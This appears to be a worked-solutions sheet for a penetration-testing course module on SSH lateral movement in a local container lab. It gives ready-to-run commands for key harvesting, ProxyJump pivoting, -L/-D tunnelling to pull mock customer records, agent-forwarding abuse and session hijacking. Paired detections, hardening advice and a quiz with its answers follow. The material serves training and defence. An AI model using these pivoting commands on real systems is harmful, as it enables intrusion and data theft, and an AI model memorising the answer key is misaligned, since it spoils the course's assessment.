# Answers: Linux Lateral Movement

Course: PEN-300, Module 14 — worked solutions

One validated path per exercise, not the only one. All work is benign and local: you are `root` in your
own throwaway Debian containers on a private, no-internet network, the `deploy` key is generated fresh
into your image, and the loot is obviously fake. Exact output (host-key fingerprints, ephemeral source
ports, OpenSSH build) varies with your host — record what you see. Commands run as the `deploy` operator
on the foothold unless marked otherwise; become them with `su - deploy`.

## Exercise 1 — Harvest SSH trust and build the edge list

```bash
su - deploy
/opt/lab/scripts/enumerate-trust.sh
cat ~/.ssh/config                         # the map
ssh-keygen -lf ~/.ssh/id_ed25519.pub      # 256 SHA256:<fp> deploy@lab (ED25519)
```

**Answer.** You hold `~/.ssh/id_ed25519` (note its SHA256 fingerprint — you will match it in the auth
logs later). `~/.ssh/config` names two hosts and the account: `web-dmz` (172.28.0.20, user `deploy`,
reachable) and `db-internal` (172.29.0.30, user `deploy`) with **`ProxyJump web-dmz`** — i.e. the
objective sits *behind* the relay. The edge list:

```
foothold --(id_ed25519)--> deploy@web-dmz      (direct, edge net)
web-dmz  --(id_ed25519)--> deploy@db-internal  (only from web-dmz's internal leg)
```

Harvesting is reads only — no file artefact on the foothold. ATT&CK T1552.004 (private key), T1018
(`known_hosts`/config as remote-system discovery).

## Exercise 2 — Move by key reuse to the relay

```bash
ssh db-internal hostname          # hangs / "No route to host": foothold is NOT on the internal net
ssh web-dmz hostname              # web-prod style banner -> works; prints: web-dmz
ssh web-dmz                       # interactive shell on the relay
deploy@web-dmz:~$ cat ~/.ssh/authorized_keys     # SAME pubkey as the foothold -> key reuse
deploy@web-dmz:~$ ssh-keygen -lf ~/.ssh/authorized_keys   # identical fingerprint
```

**Answer.** The direct attempt to `db-internal` fails at **layer 3** — the foothold is attached only to
the edge network (172.28.0.0/24); `db-internal` lives on 172.29.0.0/24, which the foothold cannot route
to. The relay login succeeds because the one harvested key is in `web-dmz`'s `authorized_keys`. That
same key is *also* authorised on `db-internal`, so the estate is **flat at the trust layer** (one key
opens everything) while still **segmented at layer 3** (you must route through the relay). That gap is
the whole module. ATT&CK T1021.004. Dead end worth knowing: from the foothold `ping`/direct `ssh` to the
internal host just hangs — do not mistake segmentation for a down host.

## Exercise 3 — Reach the internal target via ProxyJump

```bash
# config-driven (ProxyJump baked in): one command from the foothold
ssh db-internal 'hostname; id; cat ~/loot/*.csv'
# -> db-internal / uid=1000(deploy) / ... FLAG,pen300-m14-lateral-movement,,LAB-ONLY

# explicit, equivalent forms:
ssh -J deploy@172.28.0.20 deploy@172.29.0.30 'cat ~/loot/customer-records.csv'
ssh -o ProxyCommand='ssh -W %h:%p deploy@172.28.0.20' deploy@172.29.0.30 hostname
```

**Answer.** `ProxyJump` opens the connection to `web-dmz` and, over it, a second SSH connection to
`db-internal` that **originates from `web-dmz`** — so layer-3 segmentation is bypassed without any new
credential. The flag is `FLAG{pen300-m14-lateral-movement}` (lab-only). The defender sees **two
correlated `Accepted publickey` events**: one on `web-dmz` from 172.28.0.10 (the foothold), then one on
`db-internal` from **172.29.0.20 — web-dmz's internal IP**, not a workstation. "A login to the
crown-jewel host came from the DMZ relay" is the cleanest lateral tell here. ATT&CK T1021.004. Dead end:
if the relay had `AllowTcpForwarding no`, `-J`/`-W` would fail and you would fall back to a shell on the
relay and `ssh` onward from there (louder, leaves a session on the relay).

## Exercise 4 — Tunnel to the internal service (-L and -D)

```bash
# -L: expose db-internal:8000 on your loopback via the relay
ssh -fN -L 8000:172.29.0.30:8000 web-dmz
curl -s http://127.0.0.1:8000/customer-records.csv        # loot, no shell on the target
ss -ltnp | grep 127.0.0.1:8000                            # listener owned by ssh

# -D: SOCKS proxy - one tunnel, any internal destination (DNS resolved on the relay)
ssh -fN -D 1080 web-dmz
curl -s --socks5-hostname 127.0.0.1:1080 http://db-internal:8000/customer-records.csv
# proxychains4 nmap -sT -Pn db-internal   # the same :1080 sweeps the whole internal net

# tear down
ssh -O exit web-dmz 2>/dev/null; pkill -f 'ssh .*-fN'
```

**Answer.** `-L` fixes one remote endpoint onto a local loopback port; `-D` turns the session into a
general SOCKS proxy, so `-D` is the one that **scales to scanning the whole internal network** through a
single SSH flow — the archetypal Protocol-Tunnelling pivot. Socket artefacts: a `127.0.0.1:8000` (`-L`)
or `127.0.0.1:1080` (`-D`) listener owned by `ssh` on your side, and on the relay an outbound leg to
`172.29.0.30:8000`. ATT&CK T1572 (protocol tunnelling), T1090.001 (internal proxy). Note:
`--socks5-hostname` (not `--socks5`) makes curl resolve `db-internal` *at the relay*, which is what you
want when the name only resolves internally.

## Exercise 5 — Agent forwarding and multiplexing

```bash
eval "$(ssh-agent -s)"; ssh-add ~/.ssh/id_ed25519
ssh -A web-dmz
deploy@web-dmz:~$ echo "$SSH_AUTH_SOCK"            # /tmp/ssh-XXXX/agent.NNN  (your forwarded agent)
deploy@web-dmz:~$ ls ~/.ssh/id_* 2>/dev/null       # NOTHING: key never touched the relay
deploy@web-dmz:~$ ssh deploy@172.29.0.30 hostname  # authenticates via YOUR forwarded agent -> db-internal

# multiplexing: one master, many sessions, ONE auth event
ssh -M -S /tmp/cm-%r@%h:%p -o ControlPersist=60 web-dmz true
ssh -S /tmp/cm-%r@%h:%p web-dmz hostname
ssh -S /tmp/cm-%r@%h:%p web-dmz id
grep -c 'Accepted publickey' <(docker compose exec -T web-dmz cat /var/log/auth.log)  # fewer than sessions
```

**Answer.** With `-A`, onward auth uses the forwarded agent and **no key file is written to the relay** —
good if you distrust the relay's disk, but anyone who is root on `web-dmz` can abuse your forwarded agent
(and thus your key, everywhere it is authorised) for the life of the session, so never forward the agent
to a box you just popped — prefer `-J`. Multiplexing shares one authenticated connection: three sessions,
**one** `Accepted publickey` line — an auth-log *gap* and the mechanism behind SSH session hijacking. The
hijack requires a reachable, permissioned `ControlPath`, which is exactly why it must live under a
per-user `0700` dir, never a world-readable `/tmp` path. ATT&CK T1550.001 (alternate auth material —
forwarded agent), T1563.001 (SSH hijacking).

## Exercise 6 — Build the detections

```bash
# 1) auth logs on each node
docker compose exec db-internal /opt/lab/scripts/detect-ssh.sh
#   Accepted publickey for deploy from 172.29.0.20 ... SHA256:<fp>   <- [!] relay-sourced = pivot
docker compose exec web-dmz     /opt/lab/scripts/detect-ssh.sh
#   same SHA256:<fp> appears here too -> reused key across hosts

# 2) socket state on the relay, WHILE a pivot/tunnel is live
docker compose exec web-dmz /opt/lab/scripts/detect-pivot.sh
#   [!] RELAY FINGERPRINT: inbound SSH (from foothold) AND outbound (to db-internal)
#   forwarded listeners 127.0.0.1:1080 / :8000 owned by ssh

# 3) conntrack (VM only; cap_add NET_ADMIN)
conntrack -L -p tcp --dport 22          # foothold->relay and relay->internal flows
```

**Answer / coverage map.** **Auth-log review** catches every *authenticated* hop — the key fingerprint
(reuse when the same `SHA256:` appears across hosts) and the source IP (a login to `db-internal` sourced
from `web-dmz`'s internal 172.29.0.20 = a pivot). Its blind spot is **multiplexing/hijack**, which
produces no `Accepted publickey` line. **`ss`** catches the live **relay fingerprint** (one host holding
inbound + outbound SSH) and the loopback forward listeners, and shows the **`-D` fan-out** (one session,
many internal destinations) — but it is a point-in-time snapshot: tear the tunnel down and it is gone, so
it wants continuous polling or flow data. **conntrack** is the network-side confirmation (and the only
one that sees the fan-out without endpoint access) but needs `CAP_NET_ADMIN` + host `nf_conntrack`, so in
the default container it fails by design — run it on a VM. State each tool's blind spot in your notes.

## Exercise 7 — Build-then-detect matrix (capstone)

A representative completed matrix (last hop done via ProxyJump):

| Hop / action | Artefact / telemetry | ATT&CK | auth-log | `ss` | conntrack (VM) |
|--------------|----------------------|--------|----------|------|----------------|
| harvest trust (foothold) | reads only, no change | T1552.004 / T1018 | no | no | no |
| key reuse → web-dmz | `Accepted publickey` src=172.28.0.10, `SHA256:<fp>` | T1021.004 | **yes** | **yes** | **yes** |
| ProxyJump → db-internal | login on db **from 172.29.0.20** (relay IP) | T1021.004 | **yes** | **yes** | **yes** |
| -L / -D tunnel to loot | relay dual-socket + `127.0.0.1:1080/8000` listener | T1572 / T1090.001 | partial | **yes** | **yes** |
| agent forward | forwarded `agent.*` socket on relay, no key file | T1550.001 | partial | **yes** | **yes** |
| multiplex / hijack | control socket; **no** matching auth line | T1563.001 | **no (gap)** | **yes** | **yes** |

**Detection guidance (deliverable).** Smallest high-coverage control set: (1) **centralised key
management** (SSH CA / short-lived certs, `AuthorizedKeysCommand`) to kill the reused static key that
flattens the estate; (2) **`AllowTcpForwarding no` / `AllowAgentForwarding no`** on every host that is
not a sanctioned bastion, which breaks `-L/-R/-D` (T1572) and agent abuse at the source; (3) **`LogLevel
VERBOSE` auth logs forwarded off-host**, so a reused fingerprint and relay-sourced logins are visible
estate-wide and local tampering cannot erase them; (4) **east-west segmentation/egress control** so the
DMZ host simply cannot route to the crown-jewel network — the control that makes the chain *impossible*
rather than merely *visible*. Honest gap: pure harvesting and multiplexing/hijack leave little or no
auth-log evidence — only socket/process and flow telemetry (or behaviour analytics) see them, which is
the operator's durable advantage and the argument for cutting forwarding and key reuse off at the root.

## Self-check quiz

1. You hold one SSH private key harvested from a foothold. Why can that single key represent many edges
   in the trust graph, and what makes the estate "flat at the trust layer but segmented at layer 3"?
2. From the foothold, `ssh db-internal` hangs. Is the host down? Explain what is actually happening and
   how you confirm it.
3. How does `ProxyJump` reach a host you cannot route to, and what are the **two** auth-log events a
   defender sees when you use it?
4. Which single auth-log field most cleanly distinguishes a lateral hop into `db-internal` from a
   legitimate engineer logging in, and why?
5. Contrast `-A` (agent forwarding) with `-J` (ProxyJump) in terms of what is exposed on the relay, and
   state the opsec rule that follows.
6. Which of `-L`, `-R`, `-D` turns one SSH session into a general-purpose pivot for scanning the whole
   internal network, and what is the `ss`-visible artefact of a pivot host?
7. Why does SSH multiplexing (`ControlMaster`) create an auth-log *gap*, and why must `ControlPath` not
   live in a world-readable `/tmp` path?
8. Why can't you reliably read the kernel conntrack table from inside the default lab container, and
   what is the reproducible userspace substitute the lab uses instead?
9. Name the single `sshd_config` change that most directly breaks the tunnelling techniques in this
   module, and one legitimate use case it must still allow.
10. Your target forwards all SSH logs to a SIEM in real time. What does centralising logs let a defender
    see about *key reuse* that no single host can, and why is that decisive here?

### Answers

1. The key is authorised wherever its public half sits in some account's `authorized_keys`; a reused
   deploy/backup/ansible key is in many hosts' files, so one key = many edges (T1552.004 → T1021.004).
   The estate is **flat at the trust layer** because one credential opens many hosts, yet **segmented at
   layer 3** because you still cannot *route* to all of them directly — hence you need a forwarding path,
   not a second credential.
2. Not down — **segmentation**. The foothold is attached only to the edge network (172.28.0.0/24);
   `db-internal` is on 172.29.0.0/24 with no route from the foothold, so the TCP SYN goes nowhere and the
   client hangs. Confirm with `ip route`/`ip addr` (no path to 172.29.0.0/24) and by noting that
   `web-dmz`, which *is* dual-homed, reaches it fine.
3. It opens a connection to the jump host and, over it, opens a second SSH connection to the target that
   **originates from the jump host** (which can route to the target), forwarding the inner session back.
   The defender sees an `Accepted publickey` on the jump host sourced from the attacker, then one on the
   target sourced from the **jump host's** IP.
4. The **source IP**: a login to `db-internal` whose source is `web-dmz`'s internal address (a server),
   not a user/workstation network, is server-to-server SSH where only user-to-server was expected — the
   clearest pivot signature. (The key **fingerprint** is the complementary field for spotting reuse.)
5. `-J` forwards the *connection* — the relay only ever proxies TCP and never sees your key or agent.
   `-A` forwards your *agent*, so onward hops auth without a key file on the relay, but the relay's root
   can use your agent (and thus your key everywhere) while the session lives. Rule: **never forward your
   agent to a host you do not trust / just compromised — prefer `-J` or a scoped key.**
6. `-D` (dynamic SOCKS). The `ss` artefact of a pivot is a host holding **both** an inbound SSH session
   and outbound connections it is relaying (the dual-socket relay fingerprint), plus loopback listeners
   (`127.0.0.1:1080`/`:8000`) owned by `ssh`; a `-D` pivot additionally fans one session out to many
   internal destinations.
7. Because multiple sessions reuse one already-authenticated master connection, so only the master logs
   an `Accepted publickey` — later sessions add none (a gap). The live control socket is an
   already-authenticated channel; if it is readable by another user they can open sessions *as the
   victim* with no credential (T1563.001), so it must sit under a per-user `0700` directory.
8. The conntrack table is per-network-namespace and reading it needs `CAP_NET_ADMIN` plus the host's
   `nf_conntrack` module — neither present in an unprivileged container (Docker's own NAT conntrack lives
   in the host namespace). The reproducible substitute is `ss -tnp`, which reads `/proc` and shows every
   established hop and forwarded listener without privilege.
9. `AllowTcpForwarding no` (pair it with `AllowAgentForwarding no`) — it breaks `-L/-R/-D` and agent
   abuse at the source. It must still be allowed (ideally via a `Match` block) on a sanctioned **bastion**
   whose job is to proxy connections into a protected zone.
10. Centralised logs let the defender see **one key fingerprint accepted across many hosts/accounts** —
    the signature of a reused key — which no single host can observe because each only sees its own
    logins. It is decisive because key reuse is the root enabler of the whole chain: spot the fingerprint
    estate-wide and you have found every host the stolen key can open, and real-time forwarding also
    means local log tampering cannot erase the record.
